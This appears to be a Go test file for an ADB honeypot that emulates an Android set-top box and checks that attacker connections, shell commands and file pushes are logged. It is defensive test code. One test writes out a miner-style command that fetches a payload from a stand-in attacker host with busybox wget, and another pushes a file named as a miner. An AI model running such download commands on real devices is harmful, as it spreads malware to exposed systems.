package main

import (
	"bufio"
	"encoding/binary"
	"hash/crc32"
	"io"
	"net"
	"strings"
	"testing"
	"time"
)

func adbCliSend(t *testing.T, c net.Conn, cmd, arg0, arg1 uint32, data string) {
	t.Helper()
	var h [24]byte
	binary.LittleEndian.PutUint32(h[0:], cmd)
	binary.LittleEndian.PutUint32(h[4:], arg0)
	binary.LittleEndian.PutUint32(h[8:], arg1)
	binary.LittleEndian.PutUint32(h[12:], uint32(len(data)))
	binary.LittleEndian.PutUint32(h[16:], crc32.ChecksumIEEE([]byte(data)))
	binary.LittleEndian.PutUint32(h[20:], cmd^0xffffffff)
	c.SetWriteDeadline(time.Now().Add(3 * time.Second))
	if _, err := c.Write(h[:]); err != nil {
		t.Fatal(err)
	}
	if data != "" {
		if _, err := io.WriteString(c, data); err != nil {
			t.Fatal(err)
		}
	}
}

func adbCliRecv(t *testing.T, r *bufio.Reader) *adbMsg {
	t.Helper()
	m, err := adbRecv(r)
	if err != nil {
		t.Fatalf("recv: %v", err)
	}
	return m
}

func adbSession(t *testing.T) (net.Conn, *bufio.Reader) {
	t.Helper()
	cli, srv := net.Pipe()
	go adbConn(srv)
	cli.SetReadDeadline(time.Now().Add(10 * time.Second))
	r := bufio.NewReader(cli)
	adbCliSend(t, cli, adbCnxn, adbVer, adbMaxPay, "host::features=cmd")
	m := adbCliRecv(t, r)
	if m.cmd != adbCnxn || !strings.Contains(m.data, "Hi3798MV200") {
		t.Fatalf("CNXN reply: %#x %q", m.cmd, m.data)
	}
	return cli, r
}

func TestADBShellCommand(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 7, 0, "shell:uname -a\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	m := adbCliRecv(t, r)
	if m.cmd != adbWrte || !strings.Contains(m.data, "armv7l") {
		t.Fatalf("expected shell output, got %#x %q", m.cmd, m.data)
	}
	if m := adbCliRecv(t, r); m.cmd != adbClse {
		t.Fatalf("expected CLSE, got %#x", m.cmd)
	}
	out := logs()
	for _, want := range []string{`"trap":"adb"`, `"action":"connect"`, `"action":"exec"`, "uname -a"} {
		if !strings.Contains(out, want) {
			t.Fatalf("log missing %q in\n%s", want, out)
		}
	}
}

// The miner-style flow: OPEN a shell with no command, then the command rides
// a WRTE frame like a shell_v2 stdin packet.
func TestADBShellV2Stdin(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 3, 0, "shell,v2,raw:\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	cmd := "cd /data/local/tmp && busybox wget http://evil.example/adb -O a"
	frame := "\x00" + string([]byte{byte(len(cmd)), 0, 0, 0}) + cmd
	adbCliSend(t, cli, adbWrte, 3, 1, frame)
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("WRTE reply %#x", m.cmd)
	}
	if m := adbCliRecv(t, r); m.cmd != adbWrte {
		t.Fatalf("expected output WRTE, got %#x", m.cmd)
	}
	out := logs()
	if !strings.Contains(out, `"action":"exec"`) || !strings.Contains(out, "busybox wget") {
		t.Fatalf("stdin command not logged:\n%s", out)
	}
}

func TestADBSyncPush(t *testing.T) {
	logs := captureLog(t)
	cli, r := adbSession(t)
	defer cli.Close()

	adbCliSend(t, cli, adbOpen, 5, 0, "sync:\x00")
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("OPEN reply %#x", m.cmd)
	}
	name := "/data/local/tmp/miner,33204"
	send := "SEND" + string([]byte{byte(len(name)), 0, 0, 0}) + name
	adbCliSend(t, cli, adbWrte, 5, 1, send)
	if m := adbCliRecv(t, r); m.cmd != adbOkay {
		t.Fatalf("WRTE reply %#x", m.cmd)
	}
	out := logs()
	if !strings.Contains(out, `"action":"push"`) || !strings.Contains(out, "/data/local/tmp/miner") {
		t.Fatalf("SEND not logged:\n%s", out)
	}
}
